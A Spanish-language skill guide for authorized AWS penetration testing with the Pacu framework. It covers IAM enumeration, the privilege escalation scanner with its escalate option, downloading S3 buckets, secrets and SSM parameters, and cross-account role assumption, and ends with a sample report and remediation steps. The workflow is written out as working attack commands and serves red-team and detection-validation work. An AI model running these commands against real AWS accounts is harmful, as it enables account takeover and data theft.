---
name: performing-cloud-penetration-testing-with-pacu
description: 'Ejecute pruebas de penetración autorizadas de AWS con Pacu, el framework de explotación de AWS de código
  abierto, para enumerar la configuración de IAM, analizar rutas de escalada de privilegios y probar el acceso a datos
  y el movimiento lateral mediante credenciales comprometidas. Utilícelo al realizar evaluaciones autorizadas de equipo
  rojo en entornos AWS, validar políticas IAM y SCP, o determinar el radio de impacto de credenciales AWS comprometidas.

  '
domain: cybersecurity
subdomain: cloud-security
tags:
- cloud-security
- aws
- pacu
- penetration-testing
- offensive-security
- iam-exploitation
nist_csf:
- PR.IR-01
- ID.AM-08
- GV.SC-06
- DE.CM-01
mitre_attack:
- T1078.004
- T1530
- T1537
- T1580
- T1068
---

# Pruebas de penetración de nube con Pacu

## Cuándo utilizarlo

- Al realizar pruebas de penetración autorizadas de entornos AWS
- Al validar la eficacia de políticas IAM, SCP y límites de permisos
- Al evaluar el radio de impacto de un conjunto de credenciales AWS comprometidas
- Al probar las capacidades de detección de GuardDuty, Security Hub y las alertas personalizadas
- Al crear ejercicios de equipo rojo contra infraestructura en la nube de AWS

**No utilizar** para pruebas no autorizadas de ninguna cuenta AWS, para probar la propia infraestructura de AWS (cubierta por el modelo de responsabilidad compartida), para ataques DDoS o volumétricos sin aprobación de AWS, ni para probar cuentas de producción sin autorización explícita y procedimientos de breakglass.

## Requisitos previos

- Autorización escrita del propietario de la cuenta AWS con alcance y reglas de compromiso definidos
- Pacu v1.5+ instalado (`pip install pacu`)
- Credenciales AWS de prueba con permisos iniciales limitados (simulan un escenario de credenciales comprometidas)
- Registro de CloudTrail habilitado para capturar toda la actividad de Pacu durante la operación
- GuardDuty habilitado para validar la detección de actividades de Pacu
- Contacto de emergencia y procedimientos de reversión documentados

## Flujo de trabajo

### Paso 1: Inicializar la sesión de Pacu y configurar las credenciales

Configure una sesión de Pacu con las credenciales de prueba y defina el alcance de la operación.

```bash
# Install Pacu
pip install pacu

# Start Pacu
pacu

# Create a new session for the engagement
Pacu > set_keys --key-alias pentest-target
# Enter Access Key ID: AKIA...
# Enter Secret Access Key: ...

# Verify identity
Pacu > whoami

# Review available modules
Pacu > list
Pacu > search iam
Pacu > search ec2
Pacu > search s3
```


### Paso 2: Enumerar la configuración de IAM

Ejecute módulos de enumeración de IAM para mapear usuarios, roles, políticas y pertenencia a grupos.

```bash
# Comprehensive IAM enumeration
Pacu > run iam__enum_users_roles_policies_groups

# Enumerate detailed permissions for the current principal
Pacu > run iam__enum_permissions

# Enumerate account authorization details (requires iam:GetAccountAuthorizationDetails)
Pacu > run iam__get_credential_report

# Enumerate role trust policies for cross-account access
Pacu > run iam__enum_roles

# Check current session data
Pacu > data iam
```


### Paso 3: Analizar rutas de escalada de privilegios

Utilice el escáner de escalada de privilegios de Pacu para identificar todos los vectores de escalada explotables.

```bash
# Run the privilege escalation scanner
Pacu > run iam__privesc_scan

# The scanner tests for 21+ escalation methods:
# Method 1:  iam:CreatePolicyVersion
# Method 2:  iam:SetDefaultPolicyVersion
# Method 3:  iam:PassRole + ec2:RunInstances
# Method 4:  iam:PassRole + lambda:CreateFunction + lambda:InvokeFunction
# Method 5:  iam:PassRole + lambda:CreateFunction + lambda:CreateEventSourceMapping
# Method 6:  iam:PassRole + glue:CreateDevEndpoint
# Method 7:  iam:PassRole + cloudformation:CreateStack
# Method 8:  iam:PassRole + datapipeline:CreatePipeline
# Method 9:  iam:CreateAccessKey
# Method 10: iam:CreateLoginProfile
# Method 11: iam:UpdateLoginProfile
# Method 12: iam:AttachUserPolicy
# Method 13: iam:AttachGroupPolicy
# Method 14: iam:AttachRolePolicy
# Method 15: iam:PutUserPolicy
# Method 16: iam:PutGroupPolicy
# Method 17: iam:PutRolePolicy
# Method 18: iam:AddUserToGroup
# Method 19: iam:UpdateAssumeRolePolicy
# Method 20: sts:AssumeRole
# Method 21: lambda:UpdateFunctionCode

# If escalation paths found, attempt exploitation
Pacu > run iam__privesc_scan --escalate
```


### Paso 4: Enumerar y probar el acceso a datos

Descubra almacenes de datos accesibles, incluidos S3, DynamoDB, RDS y Secrets Manager.

```bash
# Enumerate S3 buckets
Pacu > run s3__bucket_finder

# Download S3 bucket data for analysis
Pacu > run s3__download_bucket --bucket target-bucket --dl-names

# Enumerate EC2 instances and extract user data
Pacu > run ec2__enum
Pacu > run ec2__download_userdata

# Enumerate Lambda functions and check for secrets in environment variables
Pacu > run lambda__enum

# Enumerate Secrets Manager
Pacu > run secretsmanager__enum

# Enumerate SSM parameters (often contain secrets)
Pacu > run ssm__download_parameters

# Check for exposed EBS snapshots
Pacu > run ebs__enum_snapshots_unauth
```


### Paso 5: Probar el movimiento lateral y la persistencia

Evalúe el acceso entre cuentas, la explotación de servicios y los mecanismos de persistencia.

```bash
# Test cross-account role assumption
Pacu > run sts__assume_role --role-arn arn:aws:iam::TARGET:role/CrossAccountRole

# Enumerate Lambda for code execution opportunities
Pacu > run lambda__enum
# If lambda:UpdateFunctionCode permission exists, could inject code

# Test EC2 instance connect for lateral movement
Pacu > run ec2__enum
# Check for instances with instance profiles that have broader permissions

# Check for CodeBuild projects (potential credential access)
Pacu > run codebuild__enum

# Enumerate ECS/Fargate for container-based lateral movement
Pacu > run ecs__enum

# Export all discovered data
Pacu > data all
```


### Paso 6: Validar la detección y generar el informe

Revise si los controles de seguridad detectaron las actividades de prueba y recopile los hallazgos.

```bash
# Check GuardDuty findings generated during testing
aws guardduty list-findings \
  --detector-id $(aws guardduty list-detectors --query 'DetectorIds[0]' --output text) \
  --finding-criteria '{
    "Criterion": {
      "updatedAt": {"GreaterThanOrEqual": ENGAGEMENT_START_EPOCH}
    }
  }' --output json

# Check Security Hub findings
aws securityhub get-findings \
  --filters '{
    "CreatedAt": [{"Start": "ENGAGEMENT_START_ISO", "End": "ENGAGEMENT_END_ISO"}]
  }'

# Export Pacu session data for reporting
Pacu > export_keys --all
Pacu > data all > pacu-session-export.json

# Clean up any test artifacts created during assessment
aws iam delete-user --user-name pacu-test-user 2>/dev/null
aws iam delete-access-key --user-name pacu-test-user --access-key-id AKIA... 2>/dev/null
```


## Conceptos clave

| Término | Definición |
|------|------------|
| Pacu | Framework de explotación de AWS de código abierto mantenido por Rhino Security Labs, que proporciona capacidades de ataque modulares para pruebas de penetración autorizadas |
| Análisis de escalada de privilegios | Análisis automatizado de políticas IAM para identificar métodos conocidos de elevación de permisos desde acceso limitado hasta control administrativo |
| iam:PassRole | Acción IAM crítica que permite a un principal asignar roles a servicios AWS, posibilitando una escalada indirecta de privilegios mediante Lambda, EC2 o Glue |
| Asunción de roles entre cuentas | Uso de sts:AssumeRole para obtener credenciales temporales en otra cuenta AWS mediante configuraciones de políticas de confianza |
| Reglas de compromiso | Acuerdo documentado que define el alcance, los métodos, los tiempos y los límites de una operación de pruebas de penetración |
| Postexplotación | Actividades realizadas después del acceso inicial para demostrar el impacto, incluido el acceso a datos, el movimiento lateral y el establecimiento de persistencia |

## Herramientas y sistemas

- **Pacu**: Framework de explotación de AWS con más de 50 módulos para enumeración, escalada, persistencia y exfiltración de datos
- **CloudFox**: Herramienta de enumeración de AWS para identificar rutas de ataque desde la perspectiva de un atacante
- **Principal Mapper**: Herramienta de análisis de grafos de escalada de privilegios IAM para visualizar rutas de escalada
- **ScoutSuite**: Herramienta de evaluación de seguridad multinube para identificar errores de configuración antes de las pruebas
- **AWS CloudTrail**: Registro de auditoría para capturar todas las actividades de Pacu durante la operación

## Escenarios comunes

### Escenario: Evaluación de equipo rojo desde credenciales de desarrollador comprometidas

**Contexto**: Un ejercicio de equipo rojo simula un escenario en el que un atacante obtiene la clave de acceso AWS de un desarrollador desde un repositorio filtrado. El objetivo es determinar el máximo impacto alcanzable desde este punto de partida.

**Enfoque**:
1. Inicializar Pacu con las credenciales comprometidas y ejecutar `whoami` para confirmar la identidad
2. Ejecutar `iam__enum_permissions` para mapear los permisos efectivos del desarrollador
3. Ejecutar `iam__privesc_scan` para identificar rutas de escalada desde desarrollador hasta administrador
4. Descubrir que el desarrollador puede llamar a `iam:PassRole` + `lambda:CreateFunction`, creando una Lambda con un rol de administrador
5. Explotar la escalada para obtener credenciales temporales con nivel de administrador
6. Enumerar buckets S3, descargar datos sensibles y acceder a Secrets Manager
7. Verificar si GuardDuty detectó las actividades de escalada y acceso a datos
8. Limpiar todos los artefactos de prueba y documentar la cadena de ataque completa

**Problemas potenciales**: Los módulos de Pacu pueden ser ruidosos y generar muchas llamadas API en poco tiempo. GuardDuty puede activar hallazgos `Recon:IAMUser/MaliciousIPCaller` desde la IP del evaluador. Coordine con el equipo SOC para incluir la IP de prueba en la lista permitida o establecer un canal de comunicación claro que distinga las pruebas de los ataques reales. Limpie siempre los artefactos de persistencia después de las pruebas.

## Formato de salida

```
AWS Penetration Test Report (Pacu)
=====================================
Target Account: 123456789012
Engagement Period: 2026-02-20 to 2026-02-23
Starting Credentials: Developer role (read-only S3, Lambda invoke)
Authorization: Signed ROE document #PT-2026-015

ATTACK PATH SUMMARY:
  Starting access: S3 read-only, Lambda invoke
  Maximum access achieved: AdministratorAccess (full account compromise)
  Time to admin: 47 minutes
  Detection by GuardDuty: Yes (after 12 minutes)
  Detection by Security Hub: Yes (after 18 minutes)
  SOC response time: 45 minutes (missed the escalation window)

PACU MODULES EXECUTED:
  iam__enum_users_roles_policies_groups: SUCCESS
  iam__enum_permissions: SUCCESS
  iam__privesc_scan: 3 escalation paths found
  s3__download_bucket: 4 buckets accessed
  lambda__enum: 12 functions enumerated
  secretsmanager__enum: 8 secrets retrieved

ESCALATION PATHS EXPLOITED:
  [1] iam:PassRole + lambda:CreateFunction -> AdminRole (CRITICAL)
  [2] sts:AssumeRole -> CrossAccountProdRole (HIGH)
  [3] iam:CreatePolicyVersion on dev-policy (CRITICAL)

DATA ACCESSED:
  S3 objects downloaded: 1,247 files (2.3 GB)
  Secrets Manager values: 8 secrets including DB credentials
  SSM parameters: 23 parameters including API keys

DETECTION RESULTS:
  GuardDuty findings generated: 7
  Security Hub findings: 12
  Custom CloudWatch alarms triggered: 3
  SOC acknowledged: Yes (45 min response)

RECOMMENDATIONS:
  1. Apply permission boundaries to all developer roles
  2. Remove iam:PassRole from non-admin principals
  3. Reduce SOC response time to < 15 minutes for IAM escalation alerts
  4. Implement SCP blocking iam:CreatePolicyVersion in non-admin OUs
```

